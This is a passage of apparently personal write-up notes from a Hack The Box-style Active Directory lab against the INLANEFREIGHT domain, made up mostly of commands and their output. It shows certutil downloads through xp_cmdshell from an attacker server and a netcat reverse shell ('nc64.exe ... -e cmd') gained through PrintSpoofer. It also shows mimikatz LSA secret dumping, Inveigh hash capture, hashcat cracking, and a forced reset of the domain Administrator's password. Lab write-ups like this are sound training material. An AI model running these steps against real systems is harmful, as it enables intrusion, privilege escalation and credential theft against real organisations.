NT AUTHORITY\This Organization       Well-known group S-1-5-15     Mandatory group, Enabled by default, Enabled group                                                                                                                                             

LOCAL                                Well-known group S-1-2-0      Mandatory group, Enabled by default, Enabled group                                                                                                                                             

NT SERVICE\ALL SERVICES              Well-known group S-1-5-80-0   Mandatory group, Enabled by default, Enabled group                                                                                                                                             

NULL                                                                                                                                                                                                                                                              

NULL                                                                                                                                                                                                                                                              

PRIVILEGES INFORMATION                                                                                                                                                                                                                                            

----------------------                                                                                                                                                                                                                                            

NULL                                                                                                                                                                                                                                                              

Privilege Name                Description                               State                                                                                                                                                                                     

============================= ========================================= ========                                                                                                                                                                                  

SeAssignPrimaryTokenPrivilege Replace a process level token             Disabled                                                                                                                                                                                  

SeIncreaseQuotaPrivilege      Adjust memory quotas for a process        Disabled                                                                                                                                                                                  

SeChangeNotifyPrivilege       Bypass traverse checking                  Enabled                                                                                                                                                                                   

SeImpersonatePrivilege        Impersonate a client after authentication Enabled                                                                                                                                                                                   

SeCreateGlobalPrivilege       Create global objects                     Enabled                                                                                                                                                                                   

SeIncreaseWorkingSetPrivilege Increase a process working set            Disabled                                                                                                                                                                                  

NULL                                                                                                                                                                                                                                                              

NULL                                                                                                                                                                                                                                                              

USER CLAIMS INFORMATION                                                                                                                                                                                                                                           

-----------------------                                                                                                                                                                                                                                           

NULL                                                                                                                                                                                                                                                              

User claims unknown.                                                                                                                                                                                                                                              

NULL                                                                                                                                                                                                                                                              

Kerberos support for Dynamic Access Control on this device has been disabled.                                                                                                                                                                                     

NULL                                                                                                                                                                                                                                                              

SQL> 

```

On kali:

```
 python3 -m http.server 8000
```

Downloaded the two files required for printspoofer to work (python3 -m http.server 8000 on kali):

```
wget http://10.10.15.242:8000/PrintSpoofer64.exe
--2026-11-30 08:59:59--  http://10.10.15.242:8000/PrintSpoofer64.exe
Connecting to 10.10.15.242:8000... connected.
HTTP request sent, awaiting response... 200 OK
Length: 27136 (26K) [application/x-msdos-program]
Saving to: ‘PrintSpoofer64.exe’

PrintSpoofer64.exe           100%[==============================================>]  26.50K  --.-KB/s    in 0.06s   

2026-11-30 08:59:59 (463 KB/s) - ‘PrintSpoofer64.exe’ saved [27136/27136]

┌─[htb-student@skills-par01]─[~]
└──╼ $wget http://10.10.15.242:8000/nc64.exe                                                            
--2026-11-30 09:00:14--  http://10.10.15.242:8000/nc64.exe
Connecting to 10.10.15.242:8000... connected.
HTTP request sent, awaiting response... 200 OK
Length: 45272 (44K) [application/x-msdos-program]
Saving to: ‘nc64.exe’

nc64.exe                     100%[==============================================>]  44.21K   284KB/s    in 0.2s    

2026-11-30 09:00:14 (284 KB/s) - ‘nc64.exe’ saved [45272/45272]
```

hosted again from the host with internal network access:

```
─[htb-student@skills-par01]─[~]
└──╼ $python3 -m http.server 8000                                                                                   
Serving HTTP on 0.0.0.0 port 8000 (http://0.0.0.0:8000/) ...
172.16.7.60 - - [30/Nov/2026 09:03:38] "GET /PrintSpoofer64.exe HTTP/1.1" 200 -
172.16.7.60 - - [30/Nov/2026 09:03:38] "GET /PrintSpoofer64.exe HTTP/1.1" 200 -
172.16.7.60 - - [30/Nov/2026 09:03:58] "GET /nc64.exe HTTP/1.1" 200 -
172.16.7.60 - - [30/Nov/2026 09:03:58] "GET /nc64.exe HTTP/1.1" 200 -

```

Downloading:

```
SQL> exec xp_cmdshell 'certutil.exe -urlcache -split -f http://172.16.7.240:8000/PrintSpoofer64.exe c:\users\public\PrintSpoofer64.exe'
output                                                                                                                                                                                                                                                            

---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------   

****  Online  ****                                                                                                                                                                                                                                                

  0000  ...                                                                                                                                                                                                                                                       

  6a00                                                                                                                                                                                                                                                            

CertUtil: -URLCache command completed successfully.                                                                                                                                                                                                               

NULL                                                                                                                                                                                                                                                              

SQL> exec xp_cmdshell 'certutil.exe -urlcache -split -f http://172.16.7.240:8000/nc64.exe c:\users\public\nc64.exe'output                                                                                                                                                                                                                                                            

---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------   

****  Online  ****                                                                                                                                                                                                                                                

  0000  ...                                                                                                                                                                                                                                                       

  b0d8                                                                                                                                                                                                                                                            

CertUtil: -URLCache command completed successfully.                                                                                                                                                                                                               

NULL                                                                                                                                                                                                                                                              

SQL> 

```

starting the listener with `nc -lvnp 9001` and launching printspoofer:

```
SQL> exec xp_cmdshell 'c:\users\public\PrintSpoofer64.exe -c "c:\users\public\nc64.exe 172.16.7.240 9001 -e cmd"'
output                                                                                                                                                                                                                                                            

---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------   

[+] Found privilege: SeImpersonatePrivilege                                                                                                                                                                                                                       

[+] Named pipe listening...                                                                                                                                                                                                                                       

[+] CreateProcessAsUser() OK                                                                                                                                                                                                                                      

NULL                                                                                                                                                                                                                                                              

SQL> 

```

```
nc -lvnp 9001                                                                                                 
listening on [any] 9001 ...
connect to [172.16.7.240] from (UNKNOWN) [172.16.7.60] 51486
Microsoft Windows [Version 10.0.17763.2628]
(c) 2018 Microsoft Corporation. All rights reserved.

C:\Windows\system32>whoami
whoami
nt authority\system

C:\Windows\system32>

```

Enumerating local users:

```
C:\Windows\system32>dir c:\users
dir c:\users
 Volume in drive C has no label.
 Volume Serial Number is B8B3-0D72

 Directory of c:\users

04/30/2022  05:05 PM    <DIR>          .
04/30/2022  05:05 PM    <DIR>          ..
04/01/2022  09:36 AM    <DIR>          Administrator
04/11/2022  09:24 PM    <DIR>          administrator.INLANEFREIGHT
10/06/2021  11:31 AM    <DIR>          lab_adm
04/30/2022  05:05 PM    <DIR>          mssqlsvc
11/30/2026  08:03 AM    <DIR>          Public
               0 File(s)              0 bytes
               7 Dir(s)  17,248,555,008 bytes free

C:\Windows\system32>

```

mimikatz is uploaded using the same technique:

```
SQL> exec xp_cmdshell 'certutil.exe -urlcache -split -f http://172.16.7.240:8000/mimikatz.exe c:\users\public\mimikatz.exe'
output                                                                                                                                                                                                                                                            

---------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------------   

****  Online  ****                                                                                                                                                                                                                                                

  000000  ...                                                                                                                                                                                                                                                     

  14ae00                                                                                                                                                                                                                                                          

CertUtil: -URLCache command completed successfully.                                                                                                                                                                                                               

NULL                                        
```

running minikatz

```
c:\Users\Public>.\mimikatz.exe
.\mimikatz.exe

  .#####.   mimikatz 2.2.0 (x64) #19041 Sep 19 2022 17:44:08
 .## ^ ##.  "A La Vie, A L'Amour" - (oe.eo)
 ## / \ ##  /*** Benjamin DELPY `gentilkiwi` ( benjamin@gentilkiwi.com )
 ## \ / ##       > https://blog.gentilkiwi.com/mimikatz
 '## v ##'       Vincent LE TOUX             ( vincent.letoux@gmail.com )
  '#####'        > https://pingcastle.com / https://mysmartlogon.com ***/

mimikatz # privilege::debug
Privilege '20' OK

```

dumping lsa secrets reveals a password, which matches with the user mssqlsvc:

```
mimikatz # lsadump::secrets
Domain : SQL01
SysKey : 2cdbbee2d1fb9cfb7cf7189fa66971a6

Local name : SQL01 ( S-1-5-21-3827174835-953655006-33323432 )
Domain name : INLANEFREIGHT ( S-1-5-21-3327542485-274640656-2609762496 )
Domain FQDN : INLANEFREIGHT.LOCAL

Policy subsystem is : 1.18
LSA Key(s) : 1, default {271ef2d8-a7e6-cb85-8c70-fbdc47141c2e}
  [00] {271ef2d8-a7e6-cb85-8c70-fbdc47141c2e} bd86a206ac6981922ddbab4e0b2d37517dd963ace517b5203892f6ad94beea7f

Secret  : $MACHINE.ACC
cur/hex : d3 07 7b e0 65 76 4c e0 2e 2d 70 1b e5 8d 3e 20 57 f6 2a 4e 3e ab 4d 31 e0 a5 b1 86 7a 63 55 88 c6 1a e4 63 f3 c4 c9 bc 7e 2c 5f 17 4b 05 1b 43 14 f9 43 4f 82 88 55 66 a0 5b 2a 58 08 5b 09 f4 11 66 19 c8 a3 d5 68 03 c0 9c b1 02 98 65 0d 8a 8f 02 82 ba 30 7b d2 f4 11 54 bb 5f 0d 2a eb 91 7d 55 a2 4f c3 40 b1 13 72 0e eb 3b 46 4f 78 aa e3 54 4b 5a 4f ba d5 3a e5 f9 e5 4f c3 c5 27 06 a9 0e 17 03 62 ce 6f de 01 e9 9e 75 11 40 e5 12 5b 07 02 00 ef 37 08 c0 70 dc 48 5b 0a b8 0b 08 72 ef e3 21 db 22 2f 86 51 2a c4 52 f1 e1 cb 2f 40 76 fb 61 5b 4a d0 cc 23 66 be 50 ae aa 8e 9c 8b 88 b0 47 30 c0 b9 55 de d9 ea 02 17 0a 5f 27 02 a7 b7 98 91 1a fb 4c 23 31 0a 8c a1 fb 8a b7 9b f9 11 97 b1 11 ce a0 81 06 de 90 b6 43 e2 0b 
    NTLM:e26f732c950715d1df040b6ea540f6db
    SHA1:225a4494807123177e942cf9d1fe207613711f42
old/text: ;6bu^ur;mJ&ES&#Iu)CQZeckLZsyN >AgIv4DZ^&EX,Wu.ahRkT%c3)R+c&xcu_:]n#V1V.j[=+GTjk?l)z OaU8!c^\#`s?8/E!xy^itE>kYiBcSgohVb$P
    NTLM:6991907663e3f68922d24ac9a573e2c3
    SHA1:33058b24d5882f1dd18ce81988aa64226e2879b5

Secret  : DefaultPassword
cur/text: Sup3rS3cur3maY5ql$3rverE

Secret  : DPAPI_SYSTEM
cur/hex : 01 00 00 00 97 b7 06 17 65 87 1c d4 f9 16 f1 38 e8 18 8f f4 38 30 de b6 0d 9f 2f af c1 2d b6 54 50 e5 7f 92 8b b6 71 a1 e1 b3 d7 64 
    full: 97b7061765871cd4f916f138e8188ff43830deb60d9f2fafc12db65450e57f928bb671a1e1b3d764
    m/u : 97b7061765871cd4f916f138e8188ff43830deb6 / 0d9f2fafc12db65450e57f928bb671a1e1b3d764
old/hex : 01 00 00 00 51 9c 86 b4 cb dc 97 8b 35 9b c0 39 17 34 16 62 31 98 c1 07 ce 7d 9f 94 fc e7 2c d9 59 8a c6 07 10 78 7c 0d 9a 56 ce 0b 
    full: 519c86b4cbdc978b359bc039173416623198c107ce7d9f94fce72cd9598ac60710787c0d9a56ce0b
    m/u : 519c86b4cbdc978b359bc039173416623198c107 / ce7d9f94fce72cd9598ac60710787c0d9a56ce0b

Secret  : NL$KM
cur/hex : a2 52 9d 31 0b b7 1c 75 45 d6 4b 76 41 2d d3 21 c6 5c dd 04 24 d3 07 ff ca 5c f4 e5 a0 38 94 14 91 64 fa c7 91 d2 0e 02 7a d6 52 53 b4 f4 a9 6f 58 ca 76 00 dd 39 01 7d c5 f7 8f 4b ab 1e dc 63 
old/hex : a2 52 9d 31 0b b7 1c 75 45 d6 4b 76 41 2d d3 21 c6 5c dd 04 24 d3 07 ff ca 5c f4 e5 a0 38 94 14 91 64 fa c7 91 d2 0e 02 7a d6 52 53 b4 f4 a9 6f 58 ca 76 00 dd 39 01 7d c5 f7 8f 4b ab 1e dc 63 

Secret  : _SC_MSSQL$SQLEXPRESS / service 'MSSQL$SQLEXPRESS' with username : NT Service\MSSQL$SQLEXPRESS

Secret  : _SC_SQLTELEMETRY$SQLEXPRESS / service 'SQLTELEMETRY$SQLEXPRESS' with username : NT Service\SQLTELEMETRY$SQLEXPRESS

mimikatz # 

```

mssqlsvc:Sup3rS3cur3maY5ql$3rverE

```
sudo bloodhound-ce-python -u 'mssqlsvc' -p 'Sup3rS3cur3maY5ql$3rverE' -ns 172.16.7.3 -d inlanefreight.local -c all --zip

```

mssqlsvc is a local admin on MS01

![[Active-Directory/screen/1.png]]

```
$wget http://10.10.15.242:8000/Inveigh.ps1 
--2026-11-30 09:29:25--  http://10.10.15.242:8000/Inveigh.ps1
Connecting to 10.10.15.242:8000... connected.
HTTP request sent, awaiting response... 200 OK
Length: 303194 (296K) [application/octet-stream]
Saving to: ‘Inveigh.ps1’

Inveigh.ps1                  100%[==============================================>] 296.09K  1.14MB/s    in 0.3s    

2026-11-30 09:29:26 (1.14 MB/s) - ‘Inveigh.ps1’ saved [303194/303194]

```

uploading to the evil-winrm session

```
evil-winrm -i 172.16.7.50 -u mssqlsvc -p 'Sup3rS3cur3maY5ql$3rverE'                   

Evil-WinRM shell v3.3

Warning: Remote path completions is disabled due to ruby limitation: quoting_detection_proc() function is unimplemented on this machine                                                                                                 

Data: For more information, check Evil-WinRM Github: https://github.com/Hackplayers/evil-winrm#Remote-path-completion                                                                                                                   

Info: Establishing connection to remote endpoint

*Evil-WinRM* PS C:\Users\mssqlsvc\Documents> upload Inveigh.ps1
Info: Uploading Inveigh.ps1 to C:\Users\mssqlsvc\Documents\Inveigh.ps1

                                                             
Data: 404256 bytes of 404256 bytes copied

Info: Upload successful!

```

Capturing the hash for another user ct059:

```
*Evil-WinRM* PS C:\Users\mssqlsvc\Documents> import-module .\Inveigh.ps1
*Evil-WinRM* PS C:\Users\mssqlsvc\Documents> Invoke-Inveigh Y -NBNS Y -ConsoleOutput Y -FileOutput Y
[*] Inveigh 1.506 started at 2026-11-30T08:30:43
[+] Elevated Privilege Mode = Enabled
[+] Primary IP Address = 172.16.7.50
[+] Spoofer IP Address = 172.16.7.50
[+] ADIDNS Spoofer = Disabled
[+] DNS Spoofer = Enabled
[+] DNS TTL = 30 Seconds
[+] LLMNR Spoofer = Enabled
[+] LLMNR TTL = 30 Seconds
[+] mDNS Spoofer = Disabled
[+] NBNS Spoofer For Types 00,20 = Enabled
[+] NBNS TTL = 165 Seconds
[+] SMB Capture = Enabled
[+] HTTP Capture = Enabled
[+] HTTPS Capture = Disabled
[+] HTTP/HTTPS Authentication = NTLM
[+] WPAD Authentication = NTLM
[+] WPAD NTLM Authentication Ignore List = Firefox
[+] WPAD Response = Enabled
[+] Kerberos TGT Capture = Disabled
[+] Machine Account Capture = Disabled
[+] Console Output = Full
[+] File Output = Enabled
[+] Output Directory = C:\Users\mssqlsvc\Documents
Warning: [!] Run Stop-Inveigh to stop
[*] Press any key to stop console output
Cannot see if a key has been pressed when either application does not have a console or when console input has been redirected from a file. Try Console.In.Peek.
At C:\Users\mssqlsvc\Documents\Inveigh.ps1:6365 char:20
+                 if([Console]::KeyAvailable)
+                    ~~~~~~~~~~~~~~~~~~~~~~~
    + CategoryInfo          : OperationStopped: (:) [], InvalidOperationException
    + FullyQualifiedErrorId : System.InvalidOperationException
```

```
*Evil-WinRM* PS C:\Users\mssqlsvc\Documents> Get-Content C:\Users\mssqlsvc\Documents\Inveigh-NTLMv2.txt
CT059::INLANEFREIGHT:A1134D3FAE3A5F3D:F0E3C5F8E1C046C75E11616A93D5288C:01010000000000009715616DD780DD0121FD1A3F97CA902C0000000002001A0049004E004C0041004E0045004600520045004900470048005400010008004D005300300031000400260049004E004C0041004E00450046005200450049004700480054002E004C004F00430041004C00030030004D005300300031002E0049004E004C0041004E00450046005200450049004700480054002E004C004F00430041004C000500260049004E004C0041004E00450046005200450049004700480054002E004C004F00430041004C00070008009715616DD780DD01060004000200000008003000300000000000000000000000002000007B2E77D7E10738BD2A51AF9154D5881D82D324E72F52D2D4C8F824E3CE6220D30A001000000000000000000000000000000000000900200063006900660073002F003100370032002E00310036002E0037002E0035003000000000000000000000000000
AB920::INLANEFREIGHT:49A47D500288B2B4:6DBA51A454A236BE45BE09E8FF1463C9:010100000000000038EE9473D780DD01BC82C478938AFCCA0000000002001A0049004E004C0041004E0045004600520045004900470048005400010008004D005300300031000400260049004E004C0041004E00450046005200450049004700480054002E004C004F00430041004C00030030004D005300300031002E0049004E004C0041004E00450046005200450049004700480054002E004C004F00430041004C000500260049004E004C0041004E00450046005200450049004700480054002E004C004F00430041004C000700080038EE9473D780DD01060004000200000008003000300000000000000000000000002000007B2E77D7E10738BD2A51AF9154D5881D82D324E72F52D2D4C8F824E3CE6220D30A0010000000000000000000000000000000000009002E0063006900660073002F0049004E004C0041004E0045004600520049004700480054002E004C004F00430041004C00000000000000000000000000
*Evil-WinRM* PS C:\Users\mssq
```

Cracking the hash:

```
hashcat -m 5600 ct059.hash /usr/share/wordlists/rockyou.txt 
hashcat (v7.1.2) starting

OpenCL API (OpenCL 3.0 PoCL 6.0+debian  Linux, None+Asserts, RELOC, SPIR-V, LLVM 18.1.8, SLEEF, DISTRO, POCL_DEBUG) - Platform #1 [The pocl project]
====================================================================================================================================================
* Device #01: cpu-haswell-Intel(R) Core(TM) i5-10310U CPU @ 1.70GHz, 1469/2939 MB (512 MB allocatable), 2MCU

Minimum password length supported by kernel: 0
Maximum password length supported by kernel: 256
Minimum salt length supported by kernel: 0
Maximum salt length supported by kernel: 256

Hashes: 1 digests; 1 unique digests, 1 unique salts
Bitmaps: 16 bits, 65536 entries, 0x0000ffff mask, 262144 bytes, 5/13 rotates
Rules: 1

Optimizers applied:
* Zero-Byte
* Not-Iterated
* Single-Hash
* Single-Salt

ATTENTION! Pure (unoptimized) backend kernels selected.
Pure kernels can crack longer passwords, but drastically reduce performance.
If you want to switch to optimized kernels, append -O to your commandline.
See the above message to find out about the exact limits.

Watchdog: Temperature abort trigger set to 90c

Host memory allocated for this attack: 512 MB (823 MB free)

Dictionary cache hit:
* Filename..: /usr/share/wordlists/rockyou.txt
* Passwords.: 14344385
* Bytes.....: 139921507
* Keyspace..: 14344385

CT059::INLANEFREIGHT:a1134d3fae3a5f3d:f0e3c5f8e1c046c75e11616a93d5288c:01010000000000009715616dd780dd0121fd1a3f97ca902c0000000002001a0049004e004c0041004e0045004600520045004900470048005400010008004d005300300031000400260049004e004c0041004e00450046005200450049004700480054002e004c004f00430041004c00030030004d005300300031002e0049004e004c0041004e00450046005200450049004700480054002e004c004f00430041004c000500260049004e004c0041004e00450046005200450049004700480054002e004c004f00430041004c00070008009715616dd780dd01060004000200000008003000300000000000000000000000002000007b2e77d7e10738bd2a51af9154d5881d82d324e72f52d2d4c8f824e3ce6220d30a001000000000000000000000000000000000000900200063006900660073002f003100370032002e00310036002e0037002e0035003000000000000000000000000000:charlie1
                                                          
Session..........: hashcat
Status...........: Cracked
Hash.Mode........: 5600 (NetNTLMv2)
Hash.Target......: CT059::INLANEFREIGHT:a1134d3fae3a5f3d:f0e3c5f8e1c04...000000
Time.Started.....: Mon Nov 30 09:38:20 2026 (0 secs)
Time.Estimated...: Mon Nov 30 09:38:20 2026 (0 secs)
Kernel.Feature...: Pure Kernel (password length 0-256 bytes)
Guess.Base.......: File (/usr/share/wordlists/rockyou.txt)
Guess.Queue......: 1/1 (100.00%)
Speed.#01........:   385.1 kH/s (3.18ms) @ Accel:1024 Loops:1 Thr:1 Vec:8
Recovered........: 1/1 (100.00%) Digests (total), 1/1 (100.00%) Digests (new)
Progress.........: 2048/14344385 (0.01%)
Rejected.........: 0/2048 (0.00%)
Restore.Point....: 0/14344385 (0.00%)
Restore.Sub.#01..: Salt:0 Amplifier:0-1 Iteration:0-1
Candidate.Engine.: Device Generator
Candidates.#01...: 123456 -> lovers1
Hardware.Mon.#01.: Util: 46%

Started: Mon Nov 30 09:38:18 2026
Stopped: Mon Nov 30 09:38:22 2026
                                          
```

GenericAll over administrator:

![[Active-Directory/screen/2.png]]

```
┌─[✗]─[htb-student@skills-par01]─[~]
└──╼ $net rpc password "Administrator" "newPassword2022!" -U "INLANEFREIGHT.LOCAL"/"ct059"%"charlie1" -S "DC01"

```

```
┌─[htb-student@skills-par01]─[~]
└──╼ $crackmapexec smb 172.16.7.3 -u Administrator -p 'newPassword2022!'
SMB         172.16.7.3      445    DC01             [*] Windows 10.0 Build 17763 x64 (name:DC01) (domain:INLANEFREIGHT.LOCAL) (signing:True) (SMBv1:False)
SMB         172.16.7.3      445    DC01             [+] INLANEFREIGHT.LOCAL\Administrator:newPassword2022! (Pwn3d!)
┌─[htb-student@skills-par01]─[~]
└──╼ $evil-winrm -u Administrator -p 'newPassword2022!' -i DC01

Evil-WinRM shell v3.3

Warning: Remote path completions is disabled due to ruby limitation: quoting_detection_proc() function is unimplemented on this machine

Data: For more information, check Evil-WinRM Github: https://github.com/Hackplayers/evil-winrm#Remote-path-completion

Info: Establishing connection to remote endpoint

*Evil-WinRM* PS C:\Users\Administrator\Documents> whoami
inlanefreight\administrator
*Evil-WinRM* PS C:\Users\Administrator\Documents> cd c:\users\administrator\desktop
*Evil-WinRM* PS C:\users\administrator\desktop> cat flag.txt
acLs_f0r_th3_w1n!
*Evil-WinRM* PS C:\users\administrator\desktop> 

```